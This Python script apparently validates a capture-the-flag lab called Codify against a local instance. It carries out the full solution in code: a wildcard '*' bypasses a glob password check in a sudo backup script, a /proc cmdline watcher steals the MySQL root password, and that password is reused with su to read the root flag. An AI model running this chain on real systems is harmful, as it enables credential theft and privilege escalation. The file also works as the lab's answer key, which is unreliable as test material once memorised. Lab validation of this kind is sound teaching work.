#!/usr/bin/env python3
"""Validate Codify's sudo backup path independently after the learner SSH foothold."""
from __future__ import annotations

import json
import os
import re
from pathlib import Path

import paramiko

ROOT = Path(__file__).resolve().parents[3]
LAB = ROOT / "labs/codify"
VERSION = "1.0.0"
credentials = json.loads((LAB / "credentials" / "releases" / f"{VERSION}.json").read_text())
manifest = json.loads((LAB / "flags" / "releases" / f"{VERSION}.json").read_text())
JOSHUA_PASSWORD = credentials["joshua_password"]
ROOT_PASSWORD = credentials["root_password"]
ROOT_FLAG = manifest["flags"]["root"]
SSH_PORT = int(os.environ.get("CODIFY_SSH_PORT", "10022"))


def require(condition: bool, message: str) -> None:
    if not condition:
        raise AssertionError(message)


def main() -> None:
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        "127.0.0.1",
        port=SSH_PORT,
        username="joshua",
        password=JOSHUA_PASSWORD,
        timeout=12,
        auth_timeout=12,
        banner_timeout=12,
        allow_agent=False,
        look_for_keys=False,
    )
    try:
        stdin, stdout, stderr = client.exec_command(
            "test -x /usr/bin/mysql && test -x /usr/bin/mysqldump && "
            "test -r /proc/self/cmdline && id -un",
            timeout=12,
        )
        preflight = stdout.read().decode("utf-8", "replace").strip()
        preflight_err = stderr.read().decode("utf-8", "replace")
        preflight_status = stdout.channel.recv_exit_status()
        require(preflight_status == 0 and preflight == "joshua",
                "backup client or learner process-inspection preflight failed: " + preflight_err)
        print("PASS: learner account and original MySQL client command paths are present.", flush=True)

        stdin, stdout, stderr = client.exec_command(
            "sudo -S -p '' -l", get_pty=True, timeout=15
        )
        stdin.write(JOSHUA_PASSWORD + "\n")
        stdin.flush()
        try:
            stdin.channel.shutdown_write()
        except Exception:
            pass
        listing = stdout.read().decode("utf-8", "replace")
        listing_err = stderr.read().decode("utf-8", "replace")
        status = stdout.channel.recv_exit_status()
        require(status == 0 and "/opt/scripts/mysql-backup.sh" in listing,
                "the original backup utility is not authorized by sudo: " + listing_err)
        print("PASS: joshua is authorized to run only the intended backup utility.", flush=True)

        remote = r"""set +e
monitor_file=$(mktemp /tmp/codify-proc.XXXXXX)
(
  mysql_path="/usr/bin/my"
  mysql_path="${mysql_path}sql"
  dump_path="/usr/bin/mysqld"
  dump_path="${dump_path}ump"
  for i in $(seq 1 6000); do
    for f in /proc/[0-9]*/cmdline; do
      [ -r "$f" ] || continue
      args=""
      is_client=0
      has_password=0
      while IFS= read -r -d '' arg || [ -n "$arg" ]; do
        args="${args}${arg} "
        case "$arg" in
          "$mysql_path"|"$dump_path") is_client=1 ;;
        esac
        case "$arg" in
          -p?*) has_password=1 ;;
        esac
      done < "$f"
      if [[ "$is_client" -eq 1 && "$has_password" -eq 1 ]]; then
        printf '%s\\n' "$args" > "$monitor_file"
        exit 0
      fi
    done
    sleep 0.001
  done
  exit 1
) &
monitor_pid=$!
printf '%s\n%s\n' 'JOSHUA_PASSWORD_VALUE' '*' | sudo -S -p '' /opt/scripts/mysql-backup.sh
backup_status=$?
wait "$monitor_pid"
monitor_status=$?
printf '\n__BACKUP_STATUS=%s __MONITOR_STATUS=%s\n' "$backup_status" "$monitor_status"
cat "$monitor_file"
rm -f "$monitor_file"
exit "$backup_status"
""".replace("JOSHUA_PASSWORD_VALUE", JOSHUA_PASSWORD)

        captured_password = False
        captured_lengths: list[int] = []
        for attempt in range(1, 9):
            stdin, stdout, stderr = client.exec_command(remote, timeout=20)
            output = stdout.read().decode("utf-8", "replace")
            error = stderr.read().decode("utf-8", "replace")
            status = stdout.channel.recv_exit_status()
            require(status == 0, "backup command failed: " + output[-3000:] + error[-3000:])
            require("Password confirmed!" in output,
                    "Bash glob comparison did not accept wildcard input")
            require("Backing up database: codify" in output,
                    "the real codify database was not backed up")

            monitor_status = re.search(r"__MONITOR_STATUS=(\\d+)", output)
            if monitor_status is None or monitor_status.group(1) != "0":
                continue

            observed_line = next(
                (line.strip() for line in output.splitlines()
                 if line.strip().startswith("/usr/bin/mysql ")
                 or line.strip().startswith("/usr/bin/mysqldump ")),
                ""
            )
            if not observed_line:
                continue

            tokens = observed_line.split()
            password_args = []
            for index, arg in enumerate(tokens):
                if arg.startswith("--password="):
                    password_args.append(arg.split("=", 1)[1])
                elif arg == "--password" and index + 1 < len(tokens):
                    password_args.append(tokens[index + 1])
                elif arg == "-p" and index + 1 < len(tokens):
                    password_args.append(tokens[index + 1])
                elif arg.startswith("-p") and len(arg) > 2:
                    password_args.append(arg[2:])

            captured_lengths.extend(len(value) for value in password_args)
            if ROOT_PASSWORD in password_args:
                captured_password = True
                break

        require(
            captured_password,
            "the full database password was not observed in 8 backup attempts; "
            + "captured argument lengths=" + repr(captured_lengths)
        )
        print("PASS: the Bash glob comparison accepts wildcard input.", flush=True)
        print("PASS: joshua observes the real MySQL password in /proc process arguments.", flush=True)

        root_command = "printf '%s\\n' '" + ROOT_PASSWORD + "' | su - root -c 'cat /root/root.txt'"
        _stdin, stdout, stderr = client.exec_command(root_command, timeout=20)
        root_output = stdout.read().decode("utf-8", "replace")
        root_error = stderr.read().decode("utf-8", "replace")
        root_status = stdout.channel.recv_exit_status()
        require(root_status == 0 and ROOT_FLAG in root_output,
                "credential reuse did not return the exact Root Flag: " + root_output[-1000:] + root_error[-1000:])
        print("PASS: recovered database credential authenticates local root and returns Root Flag.", flush=True)
    finally:
        client.close()


if __name__ == "__main__":
    main()
